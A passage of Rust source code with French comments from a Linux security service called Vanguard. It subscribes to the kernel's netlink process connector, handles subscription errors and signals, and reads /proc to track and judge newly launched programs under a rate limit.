    /// Le connecteur n'existe pas ici (EPROTONOSUPPORT) : noyau sans CONFIG_PROC_EVENTS, ou espace réseau à part.
    Absent,
    /// Le noyau refuse cet accès sans droits.
    Interdit,
    /// Aucun accusé de notre abonnement en 2 secondes, sans débordement : le noyau ne nous a pas pris.
    SansAccuse,
    /// Une cause passagère : l'accusé perdu dans un débordement du tampon, ou le noyau à court de mémoire (ENOMEM,
    /// EAGAIN dans l'accusé). Relancer peut suffire.
    Passager,
    /// L'arrêt demandé (SIGTERM, SIGINT) pendant l'ouverture.
    Arrete,
    Erreur(i32),
}

// Le texte déjà montré par l'interface (`raison`), pour qu'une erreur standard dise la même chose.
impl std::fmt::Display for Refus {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&self.raison())
    }
}

impl std::error::Error for Refus {}

impl Refus {
    pub(crate) fn raison(&self) -> String {
        match self {
            Refus::Absent => tr!(
                "Ce noyau n'a pas le connecteur de processus (CONFIG_PROC_EVENTS), ou il n'existe pas ici (espace réseau à part) : rien n'est installé.",
                "This kernel has no process connector (CONFIG_PROC_EVENTS), or it does not exist here (separate network namespace): nothing is installed."
            )
            .to_string(),
            Refus::Interdit => tr!(
                "Le noyau refuse l'abonnement au connecteur de processus sans droits : rien n'est installé ; Vanguard ne le demandera pas en root.",
                "The kernel refuses the process connector subscription without rights: nothing is installed; Vanguard will not ask for it as root."
            )
            .to_string(),
            Refus::SansAccuse => tr!(
                "Le noyau n'a pas confirmé l'abonnement en 2 secondes (conteneur, espace de noms ?) : rien n'est installé. Ce qui arriverait quand même viendrait d'un autre abonné et ne se compte pas.",
                "The kernel did not confirm the subscription within 2 seconds (container, namespace?): nothing is installed. Whatever still arrived would come from another subscriber and does not count."
            )
            .to_string(),
            Refus::Passager => tr!(
                "Le noyau n'a pas pu confirmer l'abonnement, pour une cause passagère (son tampon a débordé, ou il manquait de mémoire) : rien n'est installé ; réessayez dans un instant.",
                "The kernel could not confirm the subscription, for a passing cause (its buffer overflowed, or it was short of memory): nothing is installed; try again in a moment."
            )
            .to_string(),
            Refus::Arrete => tr!(
                "Arrêt demandé pendant l'ouverture du veilleur : rien n'est installé.",
                "Stop requested while the watcher was opening: nothing is installed."
            )
            .to_string(),
            Refus::Erreur(e) => trf!(
                "Le connecteur de processus ne s'ouvre pas ({}) : rien n'est installé.",
                "The process connector does not open ({}): nothing is installed.",
                std::io::Error::from_raw_os_error(*e)
            ),
        }
    }

    fn depuis_errno(e: i32) -> Refus {
        match e {
            // ECONNREFUSED : la prise s'ouvre, mais aucun connecteur n'y répond (un espace réseau à part, celui
            // de `unshare -rn`).
            libc::EPROTONOSUPPORT | libc::ECONNREFUSED => Refus::Absent,
            libc::EPERM | libc::EACCES => Refus::Interdit,
            e => Refus::Erreur(e),
        }
    }

    /// La sortie du service sur ce refus. 77, que l'unité ne relance jamais, seulement quand relancer n'y changerait
    /// rien (pas de connecteur, abonnement interdit, noyau qui ne nous prend pas) ; une cause passagère ou imprévue
    /// sort en 1 pour que systemd relance (StartLimitBurst borne les relances) ; l'arrêt demandé sort en 0.
    fn sortie(&self) -> i32 {
        match self {
            Refus::Absent | Refus::Interdit | Refus::SansAccuse => SORTIE_REFUS,
            Refus::Passager | Refus::Erreur(_) => 1,
            Refus::Arrete => 0,
        }
    }
}

/// Ce que dit l'erreur rendue par le noyau dans l'accusé de notre abonnement. ENOMEM et EAGAIN sont passagers
/// (l'état de l'abonnement n'a pas pu être alloué) : jamais un refus définitif.
fn resultat_de_l_accuse(err: u32) -> Result<(), Refus> {
    match i32::try_from(err).unwrap_or(-1) {
        0 => Ok(()),
        libc::EPERM | libc::EACCES => Err(Refus::Interdit),
        libc::ENOMEM | libc::EAGAIN | libc::ENOBUFS => Err(Refus::Passager),
        e => Err(Refus::Erreur(e)),
    }
}

fn errno() -> i32 {
    std::io::Error::last_os_error().raw_os_error().unwrap_or(0)
}

/// Une prise netlink à nous, fermée une seule fois quand elle disparaît.
struct Prise(i32);

impl Drop for Prise {
    fn drop(&mut self) {
        // SAFETY: le descripteur a été ouvert par `ouvrir_prise` et n'est fermé qu'ici, une fois.
        unsafe {
            libc::close(self.0);
        }
    }
}

/// La prise du connecteur, dès que la demande d'abonnement est partie : le désabonnement part quand elle disparaît,
/// même si l'ouverture du veilleur échoue ensuite (accusé manquant, arrêt demandé). Sans lui, le noyau compterait un
/// abonné de trop jusqu'au redémarrage (fermer la prise ne le décompte pas) et continuerait de préparer un message
/// par fork, exec et fin du système. Un désabonnement que le noyau n'avait pas compté ne décompte rien : il tient
/// l'état de l'abonnement par prise.
struct Abonnement(Prise);

impl Drop for Abonnement {
    fn drop(&mut self) {
        let _ = envoyer(&self.0, &demande_abonnement(PROC_CN_MCAST_IGNORE, jeton_d_abonnement()));
    }
}

/// Le tampon de réception demandé : une rafale de lancements (une compilation) en remplit vite un petit. Sans droits,
/// le noyau le plafonne (rmem_max) ; la taille obtenue est relue et notée.
const TAMPON_VOULU: i32 = 4 << 20;

fn adresse_netlink(groupes: u32) -> libc::sockaddr_nl {
    // SAFETY: sockaddr_nl est une structure C sans pointeur, valide remplie de zéros (son bourrage est privé).
    let mut adresse: libc::sockaddr_nl = unsafe { std::mem::zeroed() };
    #[allow(clippy::cast_possible_truncation, clippy::cast_sign_loss)]
    {
        // AF_NETLINK (16) tient dans sa_family_t ; sinon la famille inconnue fait refuser l'envoi par le noyau.
        adresse.nl_family = libc::sa_family_t::try_from(libc::AF_NETLINK).unwrap_or_default();
    }
    adresse.nl_groups = groupes;
    adresse
}

fn taille_de<T>() -> libc::socklen_t {
    libc::socklen_t::try_from(std::mem::size_of::<T>()).unwrap_or(0)
}

/// Une prise netlink du protocole donné, abonnée aux `groupes`. On ne pose jamais NETLINK_NO_ENOBUFS : il cacherait
/// les pertes, qu'on veut compter.
fn ouvrir_prise(protocole: i32, groupes: u32) -> Result<Prise, Refus> {
    // SAFETY: socket ne prend que des entiers ; le descripteur rendu est confié à `Prise`, qui le fermera.
    let fd = unsafe { libc::socket(libc::AF_NETLINK, libc::SOCK_DGRAM | libc::SOCK_CLOEXEC, protocole) };
    if fd < 0 {
        return Err(Refus::depuis_errno(errno()));
    }
    let prise = Prise(fd);
    let adresse = adresse_netlink(groupes);
    let voulu = TAMPON_VOULU;
    // SAFETY: chaque appel reçoit un pointeur vers une valeur à nous, vivante pendant l'appel, et sa taille exacte.
    let lie = unsafe {
        libc::setsockopt(
            fd,
            libc::SOL_SOCKET,
            libc::SO_RCVBUF,
            (&raw const voulu).cast(),
            taille_de::<i32>(),
        );
        libc::bind(fd, (&raw const adresse).cast(), taille_de::<libc::sockaddr_nl>())
    };
    if lie < 0 {
        return Err(Refus::depuis_errno(errno()));
    }
    Ok(prise)
}

/// La taille du tampon de réception obtenue (le noyau la double pour sa comptabilité, d'où ce qu'il rend).
fn tampon_obtenu(prise: &Prise) -> usize {
    let mut taille: i32 = 0;
    let mut longueur = taille_de::<i32>();
    // SAFETY: getsockopt écrit au plus `longueur` octets dans `taille`, à nous et vivante pendant l'appel.
    let r = unsafe {
        libc::getsockopt(
            prise.0,
            libc::SOL_SOCKET,
            libc::SO_RCVBUF,
            (&raw mut taille).cast(),
            &raw mut longueur,
        )
    };
    if r < 0 { 0 } else { usize::try_from(taille).unwrap_or(0) }
}

/// Envoie un message au noyau (adresse netlink 0).
fn envoyer(prise: &Prise, message: &[u8]) -> bool {
    let adresse = adresse_netlink(0);
    // SAFETY: le message et l'adresse sont à nous, vivants pendant l'appel, passés avec leur taille exacte.
    let envoye = unsafe {
        libc::sendto(
            prise.0,
            message.as_ptr().cast(),
            message.len(),
            0,
            (&raw const adresse).cast(),
            taille_de::<libc::sockaddr_nl>(),
        )
    };
    usize::try_from(envoye).ok() == Some(message.len())
}

enum Recu {
    Octets(usize),
    /// Le tampon a débordé (ENOBUFS) : des événements sont perdus.
    Perdus,
    /// Rien à lire pour l'instant (EAGAIN) : la file est vide.
    Vide,
    /// Interrompu (EINTR), ou un message vide : rien à lire maintenant, mais rien ne dit que la file est vide.
    Interrompu,
    Erreur(i32),
}

fn recevoir(prise: &Prise, tampon: &mut [u8]) -> Recu {
    // SAFETY: recv écrit au plus `tampon.len()` octets dans le tampon, à nous ; MSG_DONTWAIT : jamais bloquant.
    let n = unsafe { libc::recv(prise.0, tampon.as_mut_ptr().cast(), tampon.len(), libc::MSG_DONTWAIT) };
    match usize::try_from(n) {
        Ok(0) => Recu::Interrompu,
        Ok(n) => Recu::Octets(n),
        Err(_) => match errno() {
            libc::ENOBUFS => Recu::Perdus,
            libc::EAGAIN => Recu::Vide,
            libc::EINTR => Recu::Interrompu,
            e => Recu::Erreur(e),
        },
    }
}

/// Attend qu'une des prises ait quelque chose à lire, `ms` millisecondes au plus ; rend, pour chacune, si elle a de
/// quoi lire (ou une erreur, un débordement par exemple, que recv dira).
fn attendre(prises: &[&Prise], ms: i32) -> Result<Vec<bool>, i32> {
    let debut = Instant::now();
    attendre_par(
        prises.iter().map(|p| p.0),
        ms,
        || debut.elapsed(),
        arret_demande,
        |attentes, delai| {
            let nombre = libc::nfds_t::try_from(attentes.len()).map_err(|_| libc::EOVERFLOW)?;
            // SAFETY: poll lit et écrit les `nombre` structures de la tranche, vivante pendant l'appel.
            let r = unsafe { libc::poll(attentes.as_mut_ptr(), nombre, delai) };
            resultat_attente(r, errno)
        },
    )
}

fn resultat_attente(r: i32, cause: impl FnOnce() -> i32) -> Result<i32, i32> {
    if r < 0 { Err(cause()) } else { Ok(r) }
}

/// Une interruption n'allonge pas l'attente. Un ordre d'arrêt rend aussitôt la main à la boucle.
fn attendre_par(
    prises: impl IntoIterator<Item = i32>,
    ms: i32,
    mut ecoule: impl FnMut() -> Duration,
    arret: impl Fn() -> bool,
    mut interroger: impl FnMut(&mut [libc::pollfd], i32) -> Result<i32, i32>,
) -> Result<Vec<bool>, i32> {
    let mut attentes: Vec<libc::pollfd> = prises
        .into_iter()
        .map(|fd| libc::pollfd {
            fd,
            events: libc::POLLIN,
            revents: 0,
        })
        .collect();
    let mut reste = ms;
    loop {
        match interroger(&mut attentes, reste) {
            Err(libc::EINTR) => {
                if arret() {
                    return Ok(vec![false; attentes.len()]);
                }
                let passe = i32::try_from(ecoule().as_millis()).unwrap_or(i32::MAX);
                reste = ms.saturating_sub(passe);
                if reste <= 0 {
                    return Ok(vec![false; attentes.len()]);
                }
                for p in &mut attentes {
                    p.revents = 0;
                }
            }
            Err(e) => return Err(e),
            Ok(0) => return Ok(vec![false; attentes.len()]),
            Ok(_) => {
                return attentes
                    .iter()
                    .map(|p| {
                        if p.revents & libc::POLLNVAL != 0 {
                            Err(libc::EBADF)
                        } else if p.revents & libc::POLLIN != 0 {
                            Ok(true)
                        } else if p.revents & libc::POLLHUP != 0 {
                            Err(libc::EPIPE)
                        } else {
                            Ok(p.revents & libc::POLLERR != 0)
                        }
                    })
                    .collect();
            }
        }
    }
}

/// Demandé par SIGTERM (systemctl stop) ou SIGINT : le service finit son tour, se désabonne et sort.
static ARRET: AtomicBool = AtomicBool::new(false);

extern "C" fn sur_signal(_: libc::c_int) {
    // Rien d'autre ici : seul un accès atomique est sûr dans un gestionnaire de signal.
    ARRET.store(true, Ordering::SeqCst);
}

fn arret_demande() -> bool {
    ARRET.load(Ordering::SeqCst)
}

/// Pose le gestionnaire de SIGTERM et SIGINT, et rend les actions d'avant (SIGTERM puis SIGINT) pour
/// `remettre_les_signaux` : hors du service, Ctrl-C doit retrouver son effet après l'essai d'abonnement.
fn ecouter_les_signaux() -> [libc::sigaction; 2] {
    // SAFETY: les structures sont remplies de zéros (valides pour sigaction) puis complétées (gestionnaire, masque
    // vide, aucun drapeau) ; sigaction écrit l'action d'avant dans `avant`, à nous et vivant pendant l'appel. Le
    // gestionnaire ne fait qu'écrire un booléen atomique, ce qui est sûr dans un signal.
    unsafe {
        let mut action: libc::sigaction = std::mem::zeroed();
        // sigaction prend le gestionnaire comme un entier (sighandler_t) : seul `as` convertit un pointeur de fonction.
        #[expect(
            clippy::as_conversions,
            reason = "pointeur de fonction vers sighandler_t, la forme de l'ABI de sigaction"
        )]
        {
            action.sa_sigaction = sur_signal as extern "C" fn(libc::c_int) as libc::sighandler_t;
        }
        libc::sigemptyset(&raw mut action.sa_mask);
        let mut avant: [libc::sigaction; 2] = std::mem::zeroed();
        libc::sigaction(libc::SIGTERM, &raw const action, &raw mut avant[0]);
        libc::sigaction(libc::SIGINT, &raw const action, &raw mut avant[1]);
        avant
    }
}

fn remettre_les_signaux(avant: &[libc::sigaction; 2]) {
    // SAFETY: les actions viennent de sigaction lui-même (`ecouter_les_signaux`) et sont lues pendant l'appel.
    unsafe {
        libc::sigaction(libc::SIGTERM, &raw const avant[0], std::ptr::null_mut());
        libc::sigaction(libc::SIGINT, &raw const avant[1], std::ptr::null_mut());
    }
}

fn root() -> bool {
    crate::socle::euid() == 0
}

/// Le jeton de notre abonnement. L'accusé est envoyé à tout le groupe, et son numéro (seq) est celui du compteur
/// du noyau, qui l'écrase à l'envoi (send_msg de cn_proc.c ; relevé : notre seq ne revient jamais) ; seul son champ
/// ack, notre jeton plus un, prouve que le noyau nous a pris. Le bit haut posé : jamais l'ack = 1 d'un abonné qui
/// envoie 0. Les événements qui arrivent sans cet accusé viendraient d'un autre abonné.
fn jeton_d_abonnement() -> u32 {
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or_default(|d| d.subsec_nanos());
    ((std::process::id() ^ nanos) | 0x8000_0000).min(u32::MAX - 1)
}

/// L'erreur rendue par le noyau dans l'accusé de notre abonnement (`jeton`), ou `None` si ce n'en est pas un.
fn notre_accuse(e: &EvenementProc, jeton: u32) -> Option<u32> {
    match *e {
        EvenementProc::Accuse { ack, err, .. } if ack == jeton.wrapping_add(1) => Some(err),
        _ => None,
    }
}

/// Un jeton qui n'est pas déjà dans `deja`, pour une demande renvoyée.
fn nouveau_jeton(deja: &[u32]) -> u32 {
    let mut jeton = jeton_d_abonnement();
    while deja.contains(&jeton) {
        jeton = (jeton.wrapping_add(2) | 0x8000_0000).min(u32::MAX - 1);
    }
    jeton
}

/// Au plus tant de demandes d'abonnement, la première comprise, renvoyées après un débordement.
const DEMANDES_MAX: usize = 4;

/// S'abonne et attend l'accusé, 2 secondes au plus, même sous une rafale d'événements qui ne laisse jamais la file
/// vide. Un débordement (ENOBUFS) a pu jeter notre accusé : la demande repart avec un nouveau jeton, et l'accusé de
/// l'une ou l'autre compte (le noyau tient l'abonnement par prise : une demande de plus ne le compte pas deux fois) ;
/// sans accusé après une perte, le refus est passager, jamais définitif. L'arrêt demandé se voit en 100 ms au plus.
fn ouvrir_connecteur() -> Result<Abonnement, Refus> {
    let prise = ouvrir_prise(NETLINK_CONNECTOR, CN_IDX_PROC)?;
    let premier = jeton_d_abonnement();
    let mut jetons = vec![premier];
    if !envoyer(&prise, &demande_abonnement(PROC_CN_MCAST_LISTEN, premier)) {
        return Err(Refus::depuis_errno(errno()));
    }
    // La demande est partie : le désabonnement est dû, quoi qu'il arrive ensuite.
    let abonnement = Abonnement(prise);
    let maintenant = Instant::now();
    let limite = maintenant.checked_add(Duration::from_secs(2)).unwrap_or(maintenant);
    let mut tampon = vec![0u8; 16 << 10];
    let mut perte = false;
    while let Some(reste) = limite.checked_duration_since(Instant::now())
        && !arret_demande()
    {
        let ms = i32::try_from(reste.as_millis()).unwrap_or(100).clamp(1, 100);
        if attendre(&[&abonnement.0], ms).map_err(Refus::Erreur)?.first() != Some(&true) {
            continue;
        }
        while Instant::now() < limite && !arret_demande() {
            match recevoir(&abonnement.0, &mut tampon) {
                Recu::Octets(n) => {
                    // `recv` ne rend jamais plus que le tampon ; s'il le faisait, rien de sûr à lire : une erreur.
                    let lu = tampon.get(..n).ok_or(Refus::Erreur(libc::EOVERFLOW))?;
                    for e in lire_evenements_proc(lu) {
                        if let Some(err) = jetons.iter().find_map(|&j| notre_accuse(&e, j)) {
                            return resultat_de_l_accuse(err).map(|()| abonnement);
                        }
                    }
                }
                Recu::Perdus => {
                    perte = true;
                    if jetons.len() < DEMANDES_MAX {
                        let jeton = nouveau_jeton(&jetons);
                        if envoyer(&abonnement.0, &demande_abonnement(PROC_CN_MCAST_LISTEN, jeton)) {
                            jetons.push(jeton);
                        }
                    }
                }
                Recu::Vide | Recu::Interrompu => break,
                Recu::Erreur(e) => return Err(Refus::Erreur(e)),
            }
        }
    }
    Err(refus_sans_accuse(arret_demande(), perte))
}

/// Le refus quand l'attente de l'accusé finit sans lui.
fn refus_sans_accuse(arret: bool, perte: bool) -> Refus {
    match (arret, perte) {
        (true, _) => Refus::Arrete,
        (false, true) => Refus::Passager,
        (false, false) => Refus::SansAccuse,
    }
}

// ───────────────────────────── Le veilleur ─────────────────────────────

/// Au-delà de tant de lectures de /proc par seconde (une compilation, un script qui boucle), les lancements sont
/// comptés « non lus » : le veilleur ne doit pas prendre tout un cœur.
const LECTURES_PAR_SECONDE: u32 = 500;
/// Ce qu'on juge au plus d'une ligne de commande, et ce qu'on en lit (un octet de plus : coupée ou non).
use crate::machine::agents_ia::lancement::{CMDLINE_LU, CMDLINE_MAX};

/// Ce que le veilleur a vu pendant un tour.
#[derive(Debug)]
pub(crate) enum Vu {
    Lance(Lance),
    Prise(FinPrise),
    /// Le tampon d'un des flux a débordé : des événements sont perdus, au moins un.
    Perdus(u32),
}

/// Un programme lancé, tel que le veilleur a pu le lire.
#[derive(Debug)]
pub(crate) struct Lance {
    pub pid: u32,
    pub parent: Option<u32>,
    pub lecture: Lecture,
    pub lignee: Vec<String>,
    /// Ses ancêtres connus de la table (numéro, nom court), du parent au plus ancien, `CHAINE_MAX` au plus : ce que
    /// le jugement d'un agent (`juger_agent`) remonte pour trouver un installeur.
    pub ancetres: Vec<(u32, String)>,
    /// Combien de ces ancêtres peuvent être relus dans /proc (`ANCETRES_RELUS_MAX` au plus) : ce que la rafale du
    /// moment laisse (`Veilleur::lancement`) ; les autres comptent par leur nom, et la lignée est dite non lue en
    /// entier.
    pub relectures: usize,
    /// Vanguard ou lancé par lui : jamais jugé.
    pub de_vanguard: bool,
    /// Le programme lancé, tenu par son inode avec le départ du processus (`processus::tenir`) : ce qui est haché et,
    /// s'il est certain, ce qui est gelé. `None` : parti, d'un autre compte que /proc ne nous ouvre pas, ou non lu.
    pub tenu: Option<crate::socle::processus::Tenu>,
}

pub(crate) struct Veilleur {
    connecteur: Abonnement,
    /// Les fins de prises, ou pourquoi elles ne s'écoutent pas : les lancements se voient quand même.
    prises: Result<Prise, Refus>,
    table: Table,
    rafale: (Instant, u32),
    tampon: Vec<u8>,
    /// En pause (protection en temps réel coupée) : la table suit, mais /proc n'est plus lu.
    lire: bool,
}

fn vivant(pid: u32) -> bool {
    std::path::Path::new(&format!("/proc/{pid}")).exists()
}

/// `/proc/<pid>/exe`, cmdline (bornée) et status, lus aussitôt et dans cet ordre : le programme part vite.
fn lire_proc(pid: u32) -> Lecture {
    let racine = PathBuf::from(format!("/proc/{pid}"));
    let exe = std::fs::read_link(racine.join("exe"))
        .ok()
        .map(|l| l.to_string_lossy().into_owned());
    let cmdline = std::fs::File::open(racine.join("cmdline")).ok().and_then(|f| {
        let mut octets = Vec::new();
        f.take(CMDLINE_LU).read_to_end(&mut octets).ok().map(|_| octets)
    });
    let status = std::fs::read(racine.join("status")).ok().map(|o| status_lisible(&o));
    lecture_de(pid, exe, cmdline.as_deref(), status.as_deref())
}

/// Le texte de `/proc/<pid>/status`, lu en octets : le noyau y écrit le nom court tel quel (seuls \n et \\ sont
/// échappés), et un seul octet qui n'est pas de l'UTF-8 ferait perdre tout le fichier, nom, parent et état compris.
fn status_lisible(octets: &[u8]) -> String {
    String::from_utf8_lossy(octets).into_owned()
}

/// Le budget d'un tour : au plus tant de messages par flux et tant de temps en tout. Au-delà, le tour rend la main
/// même si la file n'est pas vide (le noyau garde le reste, ou le compte en débordement) : sous une rafale sans fin
/// (une fork bomb, des exec en boucle), le service doit encore voir l'arrêt demandé, écrire son battement et ses
/// pertes, lire les fins de prises, et ne garder en mémoire qu'un tour d'événements, dont 500 lectures de /proc par
/// seconde au plus (`LECTURES_PAR_SECONDE`).
const MESSAGES_PAR_TOUR: usize = 2048;
const DUREE_DE_TOUR: Duration = Duration::from_millis(200);

/// Lit les flux prêts (`pretes`) à tour de rôle, un message à la fois, pour qu'aucun n'affame l'autre : chacun
/// jusqu'à ce qu'il soit vide ou ait lu `budget` messages, et tous jusqu'à ce que le tour ait duré `duree` ou que
/// l'arrêt soit demandé. `lire(i)` lit un message du flux `i` et rend s'il y en avait un.
fn a_tour_de_role(
    pretes: &[bool],
    budget: usize,
    duree: Duration,
    arret: &dyn Fn() -> bool,
    mut lire: impl FnMut(usize) -> Result<bool, i32>,
) -> Result<(), i32> {
    let debut = Instant::now();
    let mut restants: Vec<usize> = pretes.iter().map(|&p| if p { budget } else { 0 }).collect();
    while restants.iter().any(|&r| r > 0) {
        for (i, reste) in restants.iter_mut().enumerate() {
            if *reste > 0 {
                *reste = if lire(i)? { reste.saturating_sub(1) } else { 0 };
            }
        }
        if arret() || debut.elapsed() >= duree {
            break;
        }
    }
    Ok(())
}

impl Veilleur {
    /// Ouvre les deux flux. La table part des programmes déjà en marche ; les racines sont celles du bilan
    /// (`chasse::de_vanguard`) : le programme de Vanguard et ce processus, jamais leurs ancêtres (systemd de
    /// l'utilisateur, le terminal), dont tout ce qui est lancé serait sinon écarté. Les fiches lues ici n'ont pas vu
    /// naître leurs processus : aucune ne reçoit la marque d'une racine (`Table::de_vanguard`). Une racine qui a déjà
    /// des enfants est un porteur (`Table::lancement`) : rien ne dit qu'ils sont nés après son exec. Ce processus-ci le
    /// sait mieux : ses enfants du début de `main` (`processus::enfants_d_avant`). L'arrêt demandé pendant la
    /// lecture de /proc, qui peut être longue sous charge, est vu avant de commencer.
    pub(crate) fn ouvrir() -> Result<Veilleur, Refus> {
        let connecteur = ouvrir_connecteur()?;
        let prises = ouvrir_prise(NETLINK_SOCK_DIAG, GROUPES_FINS_DE_PRISES);
        let soi = crate::protection::cle::soi::Soi::courant();
        let moi = std::process::id();
        let moi_porteur = crate::socle::processus::enfants_d_avant().is_none_or(|e| !e.is_empty());
        let liste = chasse::en_marche().map_or_default(|(l, _)| l);
        let table = table_au_depart(
            &liste,
            moi,
            moi_porteur,
            &|p, chemin| soi.est_moi(p, chemin),
            &crate::socle::processus::debut,
            &crate::socle::processus::enfants,
        );
        if arret_demande() {
            return Err(Refus::Arrete);
        }
        Ok(Veilleur {
            connecteur,
            prises,
            table,
            rafale: (Instant::now(), 0),
            tampon: vec![0u8; 64 << 10],
            lire: true,
        })
    }
}

/// La table à l'ouverture du veilleur, faite des programmes en marche (`liste`).
fn table_au_depart(
    liste: &[EnMarche],
    moi: u32,
    moi_porteur: bool,
    est_moi: &dyn Fn(u32, Option<&str>) -> bool,
    debut_de: &dyn Fn(u32) -> Option<u64>,
    enfants_de: &dyn Fn(u32) -> Option<Vec<u32>>,
) -> Table {
    let mut table = Table::default();
    for p in liste {
        // Le départ lu avant l'image : un numéro repris entre les deux garde le départ de l'autre, et la racine sera
        // revue comme un porteur.
        let debut = debut_de(p.pid);
        let racine = p.pid == moi || est_moi(p.pid, p.chemin.as_deref());
        table.inserer(p.pid, p.parent, &p.nom, racine, &vivant);
        if racine {
            table.noter_debut(p.pid, debut);
        }
    }
    table.porteurs_au_depart(moi, moi_porteur, enfants_de);
    // Toujours en pertes au départ : une rafale a pu déborder la file avant le premier recv, et l'abonnement
    // (`ouvrir_connecteur`) a pu consommer l'unique ENOBUFS ; le noyau jette alors en silence jusqu'à la file vue
    // vide (relecture adverse du lot L2(b), 6e ronde, T1). Le premier EAGAIN lève les pertes, avec un oubli et la
    // revue de chaque racine : un numéro repris entre la lecture de son départ et celle de son image garde
    // l'ancien départ, et la revue en fait un porteur.
    table.perdus();
    table
}

impl Veilleur {
    /// La taille du tampon obtenue pour le connecteur.
    fn tampon(&self) -> usize {
        tampon_obtenu(&self.connecteur.0)
    }

    /// Un tour : attendre `attente` au plus, puis lire ce qui est arrivé, dans le budget d'un tour
    /// (`MESSAGES_PAR_TOUR`, `DUREE_DE_TOUR`) : le reste attend le tour suivant. `Err` : une erreur que le service ne
    /// sait pas traiter (systemd le relance).
    pub(crate) fn tour(&mut self, attente: Duration) -> Result<Vec<Vu>, i32> {
        let ms = i32::try_from(attente.as_millis()).unwrap_or(1000);
        let pretes = match &self.prises {
            Ok(p) => attendre(&[&self.connecteur.0, p], ms),
            Err(_) => attendre(&[&self.connecteur.0], ms),
        }?;
        let mut vus = Vec::new();
        a_tour_de_role(&pretes, MESSAGES_PAR_TOUR, DUREE_DE_TOUR, &arret_demande, |i| {
            if i == 0 {
                self.lire_un_evenement(&mut vus)
            } else {
                self.lire_une_fin_de_prise(&mut vus)
            }
        })?;
        Ok(vus)
    }

    /// Un message du connecteur ; `false` : plus rien à lire.
    fn lire_un_evenement(&mut self, vus: &mut Vec<Vu>) -> Result<bool, i32> {
        let recu = recevoir(&self.connecteur.0, &mut self.tampon);
        self.table.suivre_la_file(&recu, &toujours_vanguard);
        let n = match recu {
            Recu::Octets(n) => n,
            Recu::Perdus => {
                vus.push(Vu::Perdus(1));
                return Ok(true);
            }
            Recu::Vide | Recu::Interrompu => return Ok(false),
            Recu::Erreur(e) => return Err(e),
        };
        for e in lire_evenements_proc(self.tampon.get(..n).ok_or(libc::EOVERFLOW)?) {
            match e {
                EvenementProc::Fourche { parent, enfant } => {
                    self.table.fourche(parent, enfant, &vivant);
                    // Une fourche peut avoir balayé la table (`faire_de_la_place`).
                    self.table.revoir_les_racines(&toujours_vanguard);
                }
                EvenementProc::Lancement { pid } => {
                    if let Some(l) = self.lancement(pid) {
                        vus.push(Vu::Lance(l));
                    }
                }
                EvenementProc::Fin { pid, .. } => self.table.fin(pid),
                EvenementProc::Accuse { .. } | EvenementProc::Autre => {}
            }
        }
        Ok(true)
    }

    /// Un message des fins de prises ; `false` : plus rien à lire.
    fn lire_une_fin_de_prise(&mut self, vus: &mut Vec<Vu>) -> Result<bool, i32> {
        let Ok(prise) = &self.prises else {
            return Ok(false);
        };
        match recevoir(prise, &mut self.tampon) {
            Recu::Octets(n) => {
                vus.extend(
                    lire_fins_de_prises(self.tampon.get(..n).ok_or(libc::EOVERFLOW)?)
                        .into_iter()
                        .map(Vu::Prise),
                );
                Ok(true)
            }
            Recu::Perdus => {
                vus.push(Vu::Perdus(1));
                Ok(true)
            }
            Recu::Vide | Recu::Interrompu => Ok(false),
            Recu::Erreur(e) => Err(e),
        }
    }

    fn lancement(&mut self, pid: u32) -> Option<Lance> {
        if !self.lire {
            self.table.lancement(pid, None, false, false, &vivant);
            self.table.revoir_les_racines(&toujours_vanguard);
            return None;
        }
        // Le programme tenu d'abord (il part vite), puis ses enfants, puis ce qui se lit de lui.
        let lu = if compter_lancement(&mut self.rafale, Instant::now()) {
            lire_un_lancement(pid)
        } else {
            Lu {
                lecture: Lecture::NonLu,
                tenu: None,
                enfants: None,
            }
        };
        let soi = crate::protection::cle::soi::Soi::courant();
        let mut l = porter_lancement(
            &mut self.table,
            pid,
            lu,
            &|p, chemin| soi.est_moi(p, chemin),
            &toujours_vanguard,
        );
        l.relectures = debiter_relectures(&mut self.rafale, l.relectures);
        Some(l)
    }
}

/// Compte un lancement dans la rafale de la seconde (`(début, compte)`) : `true` s'il se lit encore (au plus
/// `LECTURES_PAR_SECONDE` lectures de /proc par seconde, relectures d'ancêtres comprises).
fn compter_lancement(rafale: &mut (Instant, u32), maintenant: Instant) -> bool {
    if maintenant.duration_since(rafale.0) >= Duration::from_secs(1) {
        *rafale = (maintenant, 0);
    }
    rafale.1 = rafale.1.saturating_add(1);
    rafale.1 <= LECTURES_PAR_SECONDE
}

/// Les relectures d'ancêtres voulues (`Lance::relectures`), débitées de la rafale comme des lancements lus : 500
/// lancements d'agent par seconde ne font pas 32 000 lectures de /proc. Rend celles qui restent permises ; au-delà,
/// l'ancêtre compte par son nom, et c'est dit.
fn debiter_relectures(rafale: &mut (Instant, u32), voulues: usize) -> usize {
    let reste = usize::try_from(LECTURES_PAR_SECONDE.saturating_sub(rafale.1)).unwrap_or(0);
    let permises = voulues.min(reste);
    rafale.1 = rafale.1.saturating_add(u32::try_from(permises).unwrap_or(u32::MAX));
    permises
}

/// Ce qui est lu d'un programme lancé, dans cet ordre.
struct Lu {
    tenu: Option<crate::socle::processus::Tenu>,
    /// `processus::enfants`, lus juste après `tenu`.
    enfants: Option<Vec<u32>>,
    lecture: Lecture,
}

/// Lit le lancement de `pid` : le programme tenu (il part vite), puis ses enfants, puis /proc. Les enfants avant la
/// lecture de /proc et la reconnaissance (lente sur une grande image) : un vrai Vanguard qui lance aussitôt une
/// commande la verrait sinon comptée comme un enfant d'avant son exec, et deviendrait porteur pour toute sa vie
/// (relecture adverse du lot L2(b), 4e ronde, R3). Une course reste : un enfant né entre l'exec et cette lecture.
fn lire_un_lancement(pid: u32) -> Lu {
    lire_dans_l_ordre(
        || crate::socle::processus::tenir(pid),
        || crate::socle::processus::enfants(pid),
        || lire_proc(pid),
    )
}

/// L'ordre de `lire_un_lancement` : tenu, enfants, puis /proc.
fn lire_dans_l_ordre(
    tenir: impl FnOnce() -> Option<crate::socle::processus::Tenu>,
    enfants: impl FnOnce() -> Option<Vec<u32>>,
    lire: impl FnOnce() -> Lecture,
) -> Lu {
    let tenu = tenir();
    let enfants = enfants();
    Lu {
        tenu,
        enfants,
        lecture: lire(),
    }
}

/// Un lancement lu, porté à la table. `est_moi` : ce Vanguard (`Soi::est_moi`), par son image, jamais par un nom de
